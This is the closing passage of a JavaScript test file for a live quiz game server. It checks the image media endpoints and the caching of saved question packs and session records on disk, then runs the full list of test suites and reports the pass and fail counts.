    await waitMessage(hostWs, m => m.type === 'host:state' && m.state.phase === 'reveal');
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'next-question' } }));
    const hostQ2 = await waitMessage(hostWs, m => m.type === 'host:state' && m.state.phase === 'question' && m.state.questionIndex === 1);
    const pngUrl = hostQ2.state.currentQuestion && hostQ2.state.currentQuestion.image;
    ok(typeof pngUrl === 'string' && /^\/media\/q\/[a-f0-9]{32}$/.test(pngUrl) && pngUrl !== mediaUrl, 'Q2 PNG emits distinct /media/q/<hash>');
    const rPng = await request('GET', pngUrl, { headers: { 'Accept-Encoding': 'gzip, br' } });
    ok(rPng.status === 200 && rPng.headers['content-type'] === 'image/png' && !rPng.headers['content-encoding'], 'PNG /media/q/:hash returns image/png without gzip');
    ok(rPng.buffer.equals(pngBytes), 'PNG /media/q/:hash returns exact decoded binary bytes');

    const rBad = await request('GET', '/media/q/not-a-hash');
    const rMiss = await request('GET', '/media/q/' + '0'.repeat(32));
    ok(rBad.status === 404 && rMiss.status === 404, 'bad and unknown /media/q/:hash return 404');

    // Clearing the question bank drops the media entries (404) so stale images aren't retained.
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'return-to-lobby' } }));
    await waitMessage(adminWs, m => m.type === 'admin:state' && m.state.phase === 'lobby');
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
    await waitMessage(adminWs, m => m.type === 'admin:questions');
    const [rGoneSvg, rGonePng] = await Promise.all([request('GET', mediaUrl), request('GET', pngUrl)]);
    ok(rGoneSvg.status === 404 && rGonePng.status === 404, 'replaced question bank releases old /media/q/:hash entries');

    // Stat-cached listPacks(): save -> rename -> out-of-band edit -> corrupt negative cache -> out-of-band delete.
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'packs:save', payload: { title: 'StatCache Pack A' } }));
    const savedPacks = await waitMessage(adminWs, m => m.type === 'packs:list');
    const packEntry = savedPacks.packs.find(p => p.title === 'StatCache Pack A');
    ok(!!packEntry, 'stat-cache packs: saved pack appears in listPacks');
    const packFile = path.join(srv.PACKS_DIR, packEntry.id + '.json');
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'packs:rename', payload: { packId: packEntry.id, title: 'StatCache Pack B' } }));
    await waitMessage(adminWs, m => m.type === 'packs:list');
    ok((srv.listPacks().find(p => p.id === packEntry.id) || {}).title === 'StatCache Pack B', 'stat-cache packs: rename updates cached summary immediately');
    // Out-of-band edit on disk (bump mtime + change size).
    const rawPack = JSON.parse(fs.readFileSync(packFile, 'utf8'));
    rawPack.title = 'StatCache Pack External Edit';
    fs.writeFileSync(packFile, JSON.stringify(rawPack, null, 2), 'utf8');
    const futurePackT = new Date(Date.now() + 5000);
    fs.utimesSync(packFile, futurePackT, futurePackT);
    ok((srv.listPacks().find(p => p.id === packEntry.id) || {}).title === 'StatCache Pack External Edit', 'stat-cache packs: out-of-band disk edit invalidates cache');
    // Corrupt pack file is skipped cleanly and negative-cached across repeat calls.
    const corruptPackFile = path.join(srv.PACKS_DIR, 'corrupt-stat-pack.json');
    fs.writeFileSync(corruptPackFile, '{not-valid-json', 'utf8');
    ok(!srv.listPacks().some(p => p.id === 'corrupt-stat-pack') && !srv.listPacks().some(p => p.id === 'corrupt-stat-pack'), 'stat-cache packs: corrupt pack file is skipped cleanly on repeat listPacks calls');
    fs.unlinkSync(corruptPackFile);
    fs.unlinkSync(packFile);
    ok(!srv.listPacks().some(p => p.id === packEntry.id), 'stat-cache packs: out-of-band delete prunes cached summary');

    // Stat-cached listSessions(): create -> rename via WS -> out-of-band edit -> out-of-band delete.
    fs.mkdirSync(srv.SESSIONS_DIR, { recursive: true });
    const sessId = '20260101-120000-a1b2c3';
    const sessFile = path.join(srv.SESSIONS_DIR, sessId + '.json');
    const sessRec = {
      schemaVersion: 1, id: sessId, title: 'StatCache Session 1',
      startedAt: '2026-01-01T11:55:00.000Z', endedAt: '2026-01-01T12:00:00.000Z', outcome: 'ended',
      quizTitle: 'Test Quiz', category: '',
      players: [], stats: { playerCount: 0, aliveAtEnd: 0, questionsAsked: 0 },
      questions: { main: [], bonus: [] }
    };
    fs.writeFileSync(sessFile, JSON.stringify(sessRec), 'utf8');
    ok((srv.listSessions().find(s => s.id === sessId) || {}).title === 'StatCache Session 1', 'stat-cache sessions: newly written session appears in listSessions');
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'sessions:rename', payload: { sessionId: sessId, title: 'StatCache Session Renamed' } }));
    await waitMessage(adminWs, m => m.type === 'sessions:list');
    ok((srv.listSessions().find(s => s.id === sessId) || {}).title === 'StatCache Session Renamed', 'stat-cache sessions: sessions:rename updates cached summary immediately');
    const rawSess = JSON.parse(fs.readFileSync(sessFile, 'utf8'));
    rawSess.title = 'StatCache Session Edited';
    fs.writeFileSync(sessFile, JSON.stringify(rawSess, null, 2), 'utf8');
    const futureSessT = new Date(Date.now() + 5000);
    fs.utimesSync(sessFile, futureSessT, futureSessT);
    ok((srv.listSessions().find(s => s.id === sessId) || {}).title === 'StatCache Session Edited', 'stat-cache sessions: out-of-band edit invalidates cache');
    fs.unlinkSync(sessFile);
    ok(!srv.listSessions().some(s => s.id === sessId), 'stat-cache sessions: out-of-band delete prunes cached summary');

    // Clean up any auto-snapshot pack created if needed; leave defaults loaded.
    try { pWs.close(); presWs.close(); hostWs.close(); adminWs.close(); } catch {}
  }
}

// ----------------------------------------------------------------------------
// Run everything
// ----------------------------------------------------------------------------
(async () => {
  // Start the imported server on a random port.
  await new Promise((resolve, reject) => {
    server.listen(0, '127.0.0.1', resolve);
    server.on('error', reject);
  });
  console.log('Test server listening on port ' + getPort() + '\n');

  try {
    unitTests();
    await httpTests();
    await wsTests();
    await hostScreenTests();
    await bonusBugTest();
    await magicLinkTests();
    await brandingTests();
    await quizTitleTests();
    await presentationTests();
    await themeAndLevelTests();
    await publicBaseUrlTests();
    await questionImageTests();
    await csvTests();
    await liveTallyTests();
    await emptyStartTests();
    await returnToLobbyTests();
    await consentTextTests();
    await playerReconnectTests();
    await joinRateLimitTests();
    await healthEndpointTests();
    await ssrfGuardTests();
    await v111SecurityFixTests();
    await keyRemintTests();
    await wsRobustnessTests();
    await eventHardeningTests();
    await followUpHardeningTests();
    await savedBankRestartTests();
    await presentationPolishTests();
    await presenterViewTests();
    await questionTimerTests();
    await packLibraryTests();
    await questionPreviewTests();
    await sessionHistoryTests();
    await slidingSessionTests();
    await perfRegressionTests();
    await a11yMarkupTests();
    await stateSweepTests(); // fast-forwards the sweep clock: every earlier session / magic link expires here
    await dataWipeTests();   // run last — it removes data files
  } catch (e) {
    console.error('\nTest run aborted by exception:', e);
    fail++;
  }

  console.log('\n--------------------------------------------------');
  console.log(`\x1b[1mResult: ${pass} passed, ${fail} failed\x1b[0m`);
  if (failures.length) {
    console.log('Failures:');
    failures.forEach(f => console.log('  - ' + f.name + (f.detail ? '\n      ' + f.detail : '')));
  }
  console.log('--------------------------------------------------');

  // Shut down cleanly so the process exits.
  server.close();
  setTimeout(() => process.exit(fail === 0 ? 0 : 1), 200);
})();
